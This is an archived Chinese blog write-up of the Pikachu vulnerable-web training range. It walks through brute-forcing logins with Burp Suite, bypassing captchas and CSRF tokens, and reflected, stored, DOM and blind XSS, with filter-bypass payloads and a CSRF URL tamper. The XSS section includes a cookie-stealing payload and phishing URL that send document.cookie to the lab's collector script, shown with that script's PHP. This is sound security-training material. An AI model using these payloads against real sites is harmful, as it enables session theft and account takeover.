---
title: Pikachu靶场通关记录
author: asuka39
blog_name: Home | a39's blog
blog_url: https://asuka39.github.io/
source_url: https://asuka39.github.io/posts/2022-08-28-pikachu
published_at: '2022-08-28'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: Web安全入门 Pikachu靶场通关记录
license: 版权归原作者所有
content_hash: sha256:0393b0ffde75dc2c30f041a28ad5bed1fad5727de66b856a9048229a11d27b04
---

> **原文标题**：Pikachu靶场通关记录
> **作者 / 博客**：asuka39（[Home | a39's blog](https://asuka39.github.io/)）
> **原文链接**：<https://asuka39.github.io/posts/2022-08-28-pikachu>
> **发布日期**：2022-08-28 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

28 Aug 2022

- *如果发现几张图片排版不美观，其实是画廊未成功渲染，只需刷新一次就好*

## 暴力破解

### 概述

“暴力破解”是一攻击具手段，在web攻击中，一般会使用这种手段对应用系统的认证信息进行获取。 其过程就是使用大量的认证信息在认证接口进行尝试登录，直到得到正确的结果。 为了提高效率，暴力破解一般会使用带有字典的工具来进行自动化操作。 理论上来说，大多数系统都是可以被暴力破解的，只要攻击者有足够强大的计算能力和时间，所以断定一个系统是否存在暴力破解漏洞，其条件也不是绝对的。 我们说一个web应用系统存在暴力破解漏洞，一般是指该web应用系统没有采用或者采用了比较弱的认证安全策略，导致其被暴力破解的“可能性”变的比较高。 这里的认证安全策略, 包括：

- 是否要求用户设置复杂的密码
- 是否每次认证都使用安全的验证码（想想你买火车票时输的验证码～）或者手机otp
- 是否对尝试登录的行为进行判断和限制（如：连续5次错误登录，进行账号锁定或IP地址锁定等）
- 是否采用了双因素认证
- … …

千万不要小看暴力破解漏洞,往往这种简单粗暴的攻击方式带来的效果是超出预期的！

### 基本设置

首先需要配置火狐代理，使数据包通过BurpSuite的监控

![img](./images/01.webp)

代理地址127.0.0.1即为本地地址

点击靶场任意链接发送请求，打开BurpSuite代理（proxy）选项卡查看数据包是否被拦截

![img](./images/02.webp)

被拦截的数据包

可见，数据包被拦截成功，基本的配置就此完成了。

### 基于表单的暴力破解

打开页面，我们可以看到一个非常典型的登录页面，包含两个input元素和一个submit元素

![img](./images/03.webp)

先随便输入些什么，根据返回的信息找点线索

![img](./images/04.webp)

密码是那个数字，就是那个（掩鼻）

提交一下，复制一下返回信息

![img](./images/05.webp)

毫无疑问是错的 但是你先别急

回来看看拦截的数据（涉及隐私的一般为POST请求）

![img](./images/06.webp)

URL编码先辈会梦见赛博林檎吗（雾）

右键Send to Intruder或者Ctrl+I，观察发现只有username和password两个变量与验证相关，判断可以暴力破解。

![img](./images/07.webp)

clear默认变量，将username和password设置为要攻击的变量，攻击方式选择多字典交叉的Cluster bomb（覆盖率较高）

设置Payload，上祖传字典

![img](./images/08.png)

![img](./images/09.png)

所谓祖传其实是GitHub上找的（）

配置Option-Grep筛选返回信息以鉴别爆破成功的条目

![img](./images/10.png)

还记得一开始的返回信息吗，这时候派上用场了

开始爆破！由于字典太大我就不浪费时间流量了，暂停一下查看阶段性成果

![img](./images/11.webp)

点击设置的筛选返回信息排序，可以看到admin/123456没有报错且返回值长度与众不同，尝试登录一下

![img](./images/12.webp)

**爆破成功**

- admin/123456下面还有几个返回长度不对的账号密码，尝试登录后也不返回任何信息，应该是平台本身的bug
- 因为是第一次打靶所以记录得详细一些，之后会逐渐省略步骤偷懒

### 验证码绕过（on client）

首先依旧是非常经典的登录页面，但是多了个长相奇怪的验证码

![img](./images/13.webp)

可以思考下为什么这样的验证码生活中不常见

故意输错验证码尝试登录

![img](./images/14.webp)

可以看到验证码错误的情况下页面不发送POST请求，所以很可能验证码相关代码是写在前端的

查看页面源码

![img](./images/15.webp)

![img](./images/16.webp)

发现验证码表单和相关JavaScript源码

输入正确验证码，将POST请求数据包发送到Repeater选项卡复现，并尝试提交一个错误的验证码

![img](./images/17.webp)

![img](./images/18.webp)

可以看到只返回username or password is not exists而非验证码错误，说明验证码不会提交给后端验证

现在可以确信验证码机制是交由前端实现的了，攻击方式也就明朗了

操作验证码正确的POST请求数据包–>Cluster bomb–>设置username、password为变量–>设置字典和筛选返回信息–>Start attack

![img](./images/19.webp)

![img](./images/20.png)

![img](./images/21.webp)

**爆破成功**

事后(?)翻翻后端代码，果然，源码仅对username和password做POST请求，进一步证实验证码机制完全交由前端实现（JavaScript实现）

![img](./images/22.webp)

现在也可以回答之前的问题了，这种完全由前端（JS、cookie等）实现的验证码机制根本无法保证安全，所以现今的验证码机制都交由更安全的后端来实现

### 验证码绕过（on server）

这次的登录页面就是生活中非常常见的形式了，验证码也是图片型的，点击或刷新都会改变验证码

![img](./images/23.gif)

首先我们还是走个流程，抓个包看看不同的输入会返回什么信息

![img](./images/24.webp)

![img](./images/25.webp)

![img](./images/26.webp)

换主题和字号了，可喜可贺可喜可贺

可以看到无论输入正确与否都会通过POST请求交由后端处理，属于典型的后端实现

服务器在生成并发送验证码图片时会把验证码信息储存在session里，而session一般会有时效，如果可以在时效内进行爆破则有可能成功

接下来发送数据包到Repeater修改账号密码尝试Send一下，看看session能不能被重复利用

![img](./images/27.webp)

浏览器页面刷新后记得改一下请求的新验证码

返回的信息是username or password is not exists，证明session是可以被重复利用的

接下来走流程爆破，不再赘述

![img](./images/28.webp)

**爆破成功**

完事我们看看后端源码

![img](./images/29.webp)

![img](./images/30.webp)

先来说说session。session其实和cookie非常相似，都负责储存用户信息以避免重复的信息验证、减轻服务器压力并优化用户浏览体验，只不过cookie储存在浏览器内而session储存在服务器内

由于没有设置时限，session默认有效时间为30分钟，这就给了我们很大的攻击空间。正确的设置方法应该是每次验证完成后销毁session里的相关信息，保证session不会被重复利用

session和cookie都包含有我们重要的身份信息，因此黑客常常设法窃取它们以绕过登录验证，所以一定要提高警惕，保护好自己浏览器里的cookie并适当及时清理，防患于未然

### token防爆破

#### token是什么？

> 百度百科
>
> *Token*在计算机身份认证中是令牌（临时）的意思，在词法分析中是标记的意思。一般作为邀请、登录系统使用。

说白了，token（“令牌”）就是一个对页面或者用户的唯一标志

那么，使用token可以通过标志页面从而防止大量重复提交请求的爆破手段吗？答案是不能

#### 应对方法

这次是一个没有验证码的毫无防备的纯良表单

![img](./images/31.webp)

但事实果真如此吗？先抓个包试试

![img](./images/32.webp)

我们发现，更改账号密码提交后返回一个csrf token error，可见数据包的确被POST去后端但是被拒绝登录了，返回的也不是username or password is not exists

来看看网页源码

![img](./images/33.webp)

![img](./images/34.gif)

原来是给页面加上了token，而且在每次页面刷新后都会发送一个新的token，而旧的token就会失效

这下似乎无解了 但是你先别急

捋一捋思路不难想到，只要写个脚本，在每次提交数据时重新获取一遍新的token不就可以顺利爆破了吗

强大的Burp Suite也内置了这个功能

我们在设置变量的时候把token也选上，并给变量token选择Recursive grep（递归查找）

![img](./images/35.png)

Option–>Redirections（重定向）里勾选上Always

![img](./images/36.webp)

Payload–>Grep-Extract里add上token的值

![img](./images/37.webp)

![img](./images/38.webp)

Payload–>Payload Options [Recursive grep]

![img](./images/39.png)

另外，start之前出现一个奇怪的报错：Error:recursive grep payloads cannot be used with multiple request threads

解决办法：新建一个最高并发为1的Resource pool并选上

![img](./images/40.webp)

这里截图没截好，应该选第二个新建的Resource pool

OK准备完毕，Start attack

![img](./images/41.webp)

其实是爆破成功了，但是后台并没有返回错误或登陆成功，应该也是bug

由此看来，token也并不能保证安全

## Cross-Site Scripting

### 概述

Cross-Site Scripting（跨站脚本）简称为“CSS”，为避免与前端叠成样式表的缩写"CSS"冲突，故又称XSS。一般XSS可以分为如下几种常见类型：

- 反射型XSS
  - 交互的数据一般不会被存在数据库里，一次性、所见即所得，一般出现在查询类页面等
- 存储型XSS
  - 交互的数据会被存在数据库里面，永久性存储，一般出现在留言板、注册等页面（危害最大）
- DOM型XSS
  - 不与后台服务器产生数据交互，是一种通过DOM操作前端代码输出的时候产生的XSS，一次性，也属于反射型（危害较小）

XSS漏洞一直被评估为web漏洞中危害较大的漏洞，在OWASP TOP10的排名中一直属于前三的江湖地位
XSS是一种发生在前端浏览器端的漏洞，所以其危害的对象也是前端用户
XSS漏洞可以用来进行钓鱼攻击、前端js挖矿、用户cookie获取… …甚至可以结合浏览器自身漏洞对用户主机进行远程控制等
形成XSS漏洞的主要原因是程序对输入和输出没有做合适的处理，导致“精心构造”的字符输出在前端时被浏览器当作有效代码解析执行从而产生危害
因此在XSS漏洞的防范上，一般会采用“对输入进行过滤”和“输出进行转义”的方式进行处理：

- 输入过滤：对输入进行过滤，不允许可能导致XSS攻击的字符输入
- 输出转义：根据输出点的位置对输出到前端的内容进行适当转义

XSS漏洞的主要测试流程如下：

1. 在目标站点上找到输入点，比如查询接口、留言板等
2. 输入一组“特殊字符+唯一识别字符”，提交后查看返回的源码是否有被做对应的处理
3. 通过搜索定位唯一识别字符，结合字符前后语法确认是否可以构造执行JavaScript的条件（构造闭合）
4. 提交构造的脚本代码（以及各种绕过方式）看是否可以成功执行，如果成功则说明存在XSS漏洞

### 反射型XSS

#### GET

现在页面上是一个非常常见的输入框

![img](./images/42.webp)

我们先来尝试输入一些特殊符号加一个方便查找的字符串：`'"<>0721`

![img](./images/43.webp)

![img](./images/44.webp)

![img](./images/45.png)

看来后端并没有对这些特殊符号进行过滤，判断可以进行攻击了

输入一段JavaScript

![img](./images/46.webp)

限制输入长度了，改改表单属性

![img](./images/47.webp)

点击提交

![img](./images/48.webp)

成功让JavaScript执行，弹出消息框

我们来看看现在的前端页面源码

```html
<div id="xssr_main">
                <p class="xssr_title">Which NBA player do you like?</p>
                <form method="get">
                    <input class="xssr_in" type="text" maxlength="20" name="message" />
                    <input class="xssr_submit" type="submit" name="submit" value="submit" />
                </form>
                <p class='notice'>who is '"<>0721,i don't care!</p>
</div>
<div id="xssr_main">
                <p class="xssr_title">Which NBA player do you like?</p>
                <form method="get">
                    <input class="xssr_in" type="text" maxlength="20" name="message" />
                    <input class="xssr_submit" type="submit" name="submit" value="submit" />
                </form>
                <p class='notice'>who is <script>alert('打个胶先')</script>,i don't care!</p>
</div>
```

原理还是非常好理解的

完毕，我们来看看后端源码片段

```php
<?php
$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "xss_reflected_get.php"){
    $ACTIVE = array('','','','','','','','active open','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

$html='';
if(isset($_GET['submit'])){
    if(empty($_GET['message'])){
        $html.="<p class='notice'>输入'kobe'试试-_-</p>";
    }else{
        if($_GET['message']=='kobe'){
            $html.="<p class='notice'>愿你和{$_GET['message']}一样，永远年轻，永远热血沸腾！</p><img src='{$PIKA_ROOT_DIR}assets/images/nbaplayer/kobe.png' />";
        }else{
            $html.="<p class='notice'>who is {$_GET['message']},i don't care!</p>";
        }
    }
}
?>
```

可以看到，后端并未对GET请求的消息做任何过滤处理，这也给了我们很多可乘之机

下面我们来看看这种XSS漏洞有什么利用的场景

因为表单提交属性是GET请求，所以我们的输入都会如实反映在URL中：

```
http://light.asuka39.top:9000/vul/xss/xss_reflected_get.php?message=%3Cscript%3Ealert%28%27%E6%89%93%E4%B8%AA%E8%83%B6%E5%85%88%27%29%3C%2Fscript%3E&submit=submit#
```

打开URL就会自动提交GET请求，执行嵌入的JavaScript代码：

![img](./images/49.webp)

所以我们就可以通过向网络散布这种暗藏恶意嵌入的链接，不知情的人以为只是正常站点（比如说某些大网站），只要他们一点开就会中招而毫无察觉

#### POST

POST型其实与GET型原理一致，但是POSY请求并不会反映到URL上，这使得漏洞利用难度增大

一般而言可以通过伪造表单页面，诱导被攻击者访问并登录伪造页面，伪造页面的JS脚本在其点击登录时向正确提交POST请求触发XSS漏洞，并将被攻击者页面重定向至正常页面，从而在被攻击者未发觉的情况下完成攻击

### 存储型XSS

来看到一个留言板

![img](./images/50.webp)

然后是基操试探一下

![img](./images/51.webp)

![img](./images/52.webp)

看起来完全不设防，开始攻击，这次来点实在的，获取cookie试试：

```html
<script>alert(document.cookie)</script>
```

![img](./images/53.webp)

你以为这就结束了吗？没那么简单

存储型XSS之所以危害大，在于它是永久型的，在后台清除掉它之前都会一直作用

![img](./images/54.gif)

原理和源码问题和反射型基本一致，只多了一个保存到数据库，因此不再赘述

### DOM型XSS

首先，DOM是什么？

> 菜鸟教程
>
> DOM (Document Object Model) 译为文档对象模型，是 HTML 和 XML 文档的编程接口。
> HTML DOM 定义了访问和操作 HTML 文档的标准方法。
> DOM 以树结构表达 HTML 文档。

![img](./images/55.webp)

HTML DOM tree

简单来说就是HTML和XML提供给外部的接口，供脚本等程序对HTML或XML内容进行操作

详细的教程和文档可以参看[菜鸟教程](https://www.runoob.com/htmldom/htmldom-tutorial.html)

OK来看看场景

似乎是一个毫无特点意义不明的输入框

![img](./images/56.webp)

随便输入，看看返回些什么

![img](./images/57.png)

输入的内容就是链接？看看源码

```html
<div id="xssd_main">
                <script>
                    function domxss(){
                        var str = document.getElementById("text").value;
                        document.getElementById("dom").innerHTML = "<a href='"+str+"'>what do you see?</a>";
                    }
                </script>
                <!--<a href="" onclick=('xss')>-->
                <input id="text" name="text" type="text"  value="" />
                <input id="button" type="button" value="click me!" onclick="domxss()" />
                <div id="dom"></div>
</div>
```

确实如此，那我们就可以层层分析构造payload了

```html
<a href='"+str+"'>what do you see?</a>

<a href=''>">what do you see?</a>

<a href='#' onclick="alert('打个胶先')">">what do you see?</a>
```

OK，那么`#' onclick="alert('打个胶先')">`就是我们的payload了

![img](./images/58.webp)

**成功**

很枯燥啊感觉，而且是不是觉得没什么冷用？来看看另一种情况

![img](./images/59.webp)

有点抽象

随便输入些什么

![img](./images/60.png)

更抽象了

看看地址栏，发现是一个GET请求

```
http://light.asuka39.top:9000/vul/xss/xss_dom_x.php?text=0721#
```

页面返回一个链接？点开看看

![img](./images/61.webp)

伤心往事？还有什么能比0721更爽的

点开链接后又多了个链接，新链接和第一种情况一样

那么应该要怎么利用呢？

先看看源码

```html
<div class="page-content">
            <div id="xssd_main">
                <script>
                    function domxss(){
                        var str = window.location.search;//获取URL内容
                        var txss = decodeURIComponent(str.split("text=")[1]);//URL解码、分割
                        var xss = txss.replace(/\+/g,' ');//内容赋值给变量
                        document.getElementById("dom").innerHTML = "<a href='"+xss+"'>就让往事都随风,都随风吧</a>";//变量内容写入链接标签
                    }
                </script>
                <!--<a href="" onclick=('xss')>-->
                <form method="get">
                <input id="text" name="text" type="text"  value="" />
                <input id="submit" type="submit" value="请说出你的伤心往事"/>
                </form>
                <div id="dom"></div>
            </div>
            <a href='#' onclick='domxss()'>有些费尽心机想要忘记的事情,后来真的就忘掉了</a>
</div>
```

捋清逻辑之后就很简单了，依然使用上次的payload：`' onclick="alert('打个胶先')">`

输入之后点击返回的第二个链接

![img](./images/58.webp)

**成功**

那么如何利用漏洞呢？

还记得提交的是GET请求吗？来看地址栏

```
http://light.asuka39.top:9000/vul/xss/xss_dom_x.php?text=%23%27+onclick%3D%22alert%28%27%E6%89%93%E4%B8%AA%E8%83%B6%E5%85%88%27%29%22%3E#
```

我们只需要把嵌入恶意代码的链接散播出去就能达到攻击的目的了

还是觉得没什么冷用吗？你的感觉是对的。实际上，DOM型XSS危害比较小，但是作为一个漏洞我们依旧有必要拿出来学习讨论（好歹算个漏洞，给个面子）

### 盲打

XSS盲打是XSS的一种应用场景

先来看这个反馈留言框

![img](./images/62.png)

日常试探一下

![img](./images/63.png)

![img](./images/64.png)

似乎没有反应，那就attack试试

![img](./images/65.png)

前端似乎没有任何反馈，是不是XSS失去了利用价值呢？其实不是，我们来看看网站管理员的页面

attack前：

![img](./images/66.webp)

确实没有进行过滤

attack后：

![img](./images/67.webp)

![img](./images/68.webp)

赛博魅魔：还不能休息哦❤

可以看到，只要管理员打开一次页面就会被攻击两次（留言框+名字框）

虽然用户前端不会受到攻击，但是管理员后台会受到攻击，这也是为什么这种场景叫做“盲打”

本质上，XSS盲打利用的就是存储型XSS漏洞

### 过滤

开发人员常常会对前端输入内容进行层层设防，其中最常用的手段之一就是过滤

“道”高一尺，“魔”高一丈，测试人员也有自己的应对方法，那就是绕过

常见的绕过方法有：

```html
前端强制绕过：直接抓包重放或修改HTML代码
大小写绕过：<SCriPt>alert('打个胶先')</ScRiPT>
拼凑绕过：<sc<script>ript>alert('打个胶先')</scr</script>ipt>
注释绕过：<scr<!--test-->ipt>alert('打个胶先')</sc<!--test-->ript>
```

当然，仅仅这些方法是不足以应对思维缜密的开发人员的

下面是网上一份比较详细的XSS绕过思维导图：

![img](./images/69.webp)

XSS绕过的方法有很多，取决于我们的扎实的前端基础、丰富的经验和巧妙的思路

OK那我们来实践一下

似乎是一个不设防的输入框？

![img](./images/70.webp)

![img](./images/71.webp)

别说0721这些话，不要怕，就是干！

**其实分号和斜杠也应该试探一下，这里疏忽了**

戳啦，过滤嘛

![img](./images/72.webp)

![img](./images/73.webp)

现在正常的手段已经不起效了，我们自然而然想到绕过过滤

尝试了几种常见手段，大小写绕过成功了：

```html
<SCriPt>alert('打个胶先')</ScRiPT>
```

![img](./images/74.webp)

![img](./images/68.webp)

**绕过成功**

来看看后端源码

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "xss_01.php"){
    $ACTIVE = array('','','','','','','','active open','','','','','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

$html = '';
if(isset($_GET['submit']) && $_GET['message'] != null){
    //这里会使用正则对<script进行替换为空,也就是过滤掉
    //正则表达式对大小写敏感
    $message=preg_replace('/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/', '', $_GET['message']);
//  $message=str_ireplace('<script>',$_GET['message']);

    if($message == 'yes'){
        $html.="<p>那就去人民广场一个人坐一会儿吧!</p>";
    }else{
        $html.="<p>别说这些'{$message}'的话,不要怕,就是干!</p>";
    }
}

?>
```

马后炮：因为这里只过滤`<script>`标签，那么我们其实也可以利用`<img>`标签进行绕过：

```html
<img src=0721 onerror="alert('打个胶先')">
```

![img](./images/68.webp)

**成功**

### htmlspecialchars()

php中的`htmlspecialchars()`函数可以把预定义的字符转换为HTML实体：

- `&`变为`&amp`
- `"`变为`&quot`
- `'`变为`&#039`
- `<`变为`&lt`
- `>`变为`&gt`

函数语法如下：

```php
htmlspecialchars(string,flags,character-set,double_encode)
```

其中可选参数flags可以规定如何处理引号、无效编码和使用哪种文档类型

有三种可用的引号类型选择：

- `ENT_COMPAT`：仅编码双引号（默认参数）
- `ENT_QUOTES`：编码双引号和单引号
- `ENT_NOQUOTES`：不编码任何引号

更多细节可以参看[W3school](https://www.w3school.com.cn/php/func_string_htmlspecialchars.asp)

那么，如果由于开发人员的疏忽并未选择编码任何引号，我们就有机可乘了

先来看一个输入框，试探一波

![img](./images/75.webp)

似乎做到了透明传输？看看源码先：

```html
<div class="page-content">

            <div id="xssr_main">
                <p class="xssr_title">人生之所有苦短,是因为你的xss学习的还不够好</p>
                <form method="get">
                    <input class="xssr_in" type="text" name="message" />
                    <input class="xssr_submit" type="submit" name="submit" value="submit" />
                </form>
                <p class='notice'>你的输入已经被记录:</p>
                <a href=''&quot;&lt;&gt;&amp;0721'>'&quot;&lt;&gt;&amp;0721</a>
            </div>
</div>
```

原来是用了`htmlspecialchars()`函数对输入进行编码，但是忘记选择编码单引号了，只要对单引号构造闭合就可以完成攻击了

构造payload：

```javascript
#' onclick='alert("打个胶先")'
```

![img](./images/58.webp)

**成功**

来看看后端代码

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "xss_02.php"){
    $ACTIVE = array('','','','','','','','active open','','','','','','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

$html='';
$html1='';
$html2='';
if(isset($_GET['submit'])){
    if(empty($_GET['message'])){
        $html.="<p class='notice'>输入点啥吧！</p>";
    }else {
        //使用了htmlspecialchars进行处理,是不是就没问题了呢,htmlspecialchars默认不对'处理
        $message=htmlspecialchars($_GET['message']);
        $html1.="<p class='notice'>你的输入已经被记录:</p>";
        //输入的内容被处理后输出到了input标签的value属性里面
//      $html2.="<input class='input' type='text' name='inputvalue' readonly='readonly' value='{$message}' style='margin-left:120px;display:block;background-color:#c0c0c0;border-style:none;'/>";
        $html2.="<a href='{$message}'>{$message}</a>";
    }
}

?>
```

### XSS常见防范措施

**总原则：输入做过滤，输出做转义**

- 过滤：根据需求做过滤。比如要求输入手机号码就只允许输入手机号码格式的数字
- 转义：对所有输出到前端的数据都根据输出点进行转义。
  - 输出到HTML中就进行HTML实体转义
  - 输出到JavaScript里就进行JavaScript转义

#### herf输出

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "xss_03.php"){
    $ACTIVE = array('','','','','','','','active open','','','','','','','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

$html='';

if(isset($_GET['submit'])){
    if(empty($_GET['message'])){
        $html.="<p class='notice'>叫你输入个url,你咋不听?</p>";
    }
    if($_GET['message'] == 'www.baidu.com'){
        $html.="<p class='notice'>我靠,我真想不到你是这样的一个人</p>";
    }else {
        //输出在a标签的href属性里面,可以使用javascript协议来执行js
        //防御:只允许http,https协议,其次在进行htmlspecialchars处理
        $message=htmlspecialchars($_GET['message'],ENT_QUOTES);
        $html.="<a href='{$message}'> 阁下自己输入的url还请自己点一下吧</a>";
    }
}

?>
```

payload：

```javascript
javascript:alert("打个胶先")
```

![img](./images/58.webp)

#### js输出

后端源码：

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "xss_04.php"){
    $ACTIVE = array('','','','','','','','active open','','','','','','','','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

$jsvar='';
$html='';

//这里讲输入动态的生成到了js中,形成xss
//javascript里面是不会对tag和字符实体进行解释的,所以需要进行js转义

//讲这个例子主要是为了让你明白,输出点在js中的xss问题,应该怎么修?
//这里如果进行html的实体编码,虽然可以解决XSS的问题,但是实体编码后的内容,在JS里面不会进行翻译,这样会导致前端的功能无法使用。
//所以在JS的输出点应该使用\对特殊字符进行转义

if(isset($_GET['submit']) && $_GET['message'] !=null){
    $jsvar=$_GET['message'];
//  $jsvar=htmlspecialchars($_GET['message'],ENT_QUOTES);
    if($jsvar == 'tmac'){
        $html.="<img src='{$PIKA_ROOT_DIR}assets/images/nbaplayer/tmac.jpeg' />";
    }
}

?>
```

前端源码片段：

```html
<script>
    $ms='0721';
    if($ms.length != 0){
        if($ms == 'tmac'){
            $('#fromjs').text('tmac确实厉害,看那小眼神..')
        }else {
//            alert($ms);
            $('#fromjs').text('无论如何不要放弃心中所爱..')
        }
    }
</script>
```

看提示输入个tamc试试（私货）：

![img](./images/76.webp)

靶场作者还是个麦迪粉

payload：

```html
'#'</script><script>alert('打个胶先')</script>
```

这样整行代码就变成了：

```html
$ms=''#'</script><script>alert('打个胶先')</script>';
```

![img](./images/58.webp)

### 实例演示

pikachu还为我们提供了一个XSS后台，可以用于实例演示

核心代码：

```php
<?php

include_once '../inc/config.inc.php';
include_once '../inc/mysql.inc.php';
$link=connect();

//这个是获取cookie的api页面

if(isset($_GET['cookie'])){
    $time=date('Y-m-d g:i:s');
    $ipaddress=getenv ('REMOTE_ADDR');
    $cookie=$_GET['cookie'];
    $referer=$_SERVER['HTTP_REFERER'];
    $useragent=$_SERVER['HTTP_USER_AGENT'];
    $query="insert cookies(time,ipaddress,cookie,referer,useragent)
    values('$time','$ipaddress','$cookie','$referer','$useragent')";
    $result=mysqli_query($link, $query);
}
header("Location:http://192.168.1.4/pikachu/index.php");//重定向到一个可信的网站

?>
<?php

// error_reporting(0);
include_once '../inc/config.inc.php';
include_once '../inc/mysql.inc.php';
$link=connect();

// 判断是否登录，没有登录不能访问
if(!check_login($link)){
    header("location:../pkxss_login.php");
}

if(isset($_GET['id']) && is_numeric($_GET['id'])){
    $id=escape($link, $_GET['id']);
    $query="delete from cookies where id=$id";
    execute($link, $query);
}

?>
```

#### 获取cookie

![img](./images/77.webp)

以反射型XSS（GET）为例

payload：

```html
<script>document.location='http://light.asuka39.top:9000/pkxss/xcookie/cookie.php?cookie=' + document.cookie;</script>
```

钓鱼URL（URL编码后）：

```
http://light.asuka39.top:9000/vul/xss/xss_reflected_get.php?message=%3Cscript%3Edocument.location%3D%27http%3A//light.asuka39.top%3A9000/pkxss/xcookie/cookie.php%3Fcookie%3D%27%20%2B%20document.cookie%3B%3C/script%3E&submit=submit/
```

后台结果：

![img](./images/78.webp)

#### 钓鱼（搁置）

#### 获取键盘记录（搁置）

## CSRF

### 概述

Cross-site request forgery 简称为“CSRF”，在CSRF的攻击场景中攻击者会伪造一个请求（这个请求一般是一个链接），然后欺骗目标用户进行点击，用户一旦点击了这个请求，整个攻击就完成了。所以CSRF攻击也成为"one click"攻击。 很多人搞不清楚CSRF的概念，甚至有时候会将其和XSS混淆，更有甚者会将其和越权问题混为一谈，这都是对原理没搞清楚导致的
这里列举一个场景解释一下，希望能够帮助理解

**场景需求：**
田所想要修改远野在购物网站www.xx.com上填写的会员地址
先看下远野是如何修改自己的密码的：
登录–>修改会员信息，提交请求–>修改成功
所以田所想要修改远野的信息，他需要拥有：

1. 登录权限
2. 修改个人信息的请求。

但是远野又不会把自己xxx网站的账号密码告诉田所，那田所怎么办？
于是他自己跑到www.xx.com上注册了一个自己的账号，然后修改了一下自己的个人信息（比如：E-mail地址），他发现修改的请求是：
`http://www.xxx.com/edit.php?email=xiaohei@88.com&Change=Change`
于是，他实施了这样一个操作：把这个链接伪装一下，在远野登录xxx网站后，欺骗他进行点击，远野点击这个链接后，个人信息就被修改了,田所就完成了攻击目的
为啥田所的操作能够实现呢？有如下几个关键点：

- 网站在用户修改个人的信息时没有过多的校验，导致这个请求容易被伪造
  - 因此，我们判断一个网站是否存在CSRF漏洞，其实就是判断其对关键信息（比如密码等敏感信息）的操作（增删改）是否容易被伪造
- 远野点击了田所发给的链接，并且这个时候远野刚好登录在购物网上
  - 如果远野安全意识高，不点击不明链接，则攻击不会成功；又或者即使远野点击了链接，但远野此时并没有登录购物网站，则攻击也不会成功

因此，要成功实施一次CSRF攻击，需要“天时，地利，人和”的条件，成功难度较高，因此被认为是危害较小的漏洞

当然，如果田所事先在xxx网的首页如果发现了一个XSS漏洞，则田所可能会这样做： 欺骗远野访问埋伏了XSS脚本（盗取cookie的脚本）的页面，远野中招，田所拿到远野的cookie，然后田所顺利登录到远野的后台，田所自己修改远野的相关信息

所以跟上面比一下，就可以看出CSRF与XSS的区别：CSRF是借用户的权限完成攻击，攻击者并没有拿到用户的权限；而XSS是直接盗取到了用户的权限，然后实施破坏。

那么如何来确认一个web系统存在CSRF漏洞呢

- 对目标网站实施增删改的地方进行标记，观察其逻辑，判断请求是否可以被伪造
  - 修改敏感信息时是否需要验证旧密码、验证邮箱等
  - 修改敏感信息时有没有使用安全的token验证
- 确认凭证的有效期
  - 关闭浏览器后cookie是否还有效
  - session是否及时过期失效

网站如果要防止CSRF攻击，则需要对敏感信息的操作实施对应的安全措施，防止这些操作被伪造的情况：

- 对敏感信息的操作使用安全的token验证
- 对敏感信息的操作增加安全的验证码
- 对敏感信息的操作实施安全的逻辑流程，比如修改密码时，需要先校验旧密码等

### CSRF（GET&POST）

一个登录页面表单，用靶场给定的账号登录一下

![img](./images/79.webp)

登录后会显示一些个人信息

![img](./images/80.webp)

修改个人信息

![img](./images/81.webp)

提交之后好像没什么能利用的地方？别急，看看BurpSuite先

![img](./images/82.webp)

发现submit的时候其实是向后台提交了一个GET请求：

```
http://light.asuka39.top:9000/vul/csrf/csrfget/csrf_get_edit.php?sex=female&phonenum=114514&add=Japan&email=114514%40homo.jp&submit=submit
```

所有要修改的信息都写在URL里了，我们改一下URL：

```
http://light.asuka39.top:9000/vul/csrf/csrfget/csrf_get_edit.php?sex=homo&phonenum=1919810&add=Tokyo&email=1919810%40homo.jp&submit=submit
```

homo的话想必性染色体事YY罢

提交一下

![img](./images/83.webp)

**修改成功**

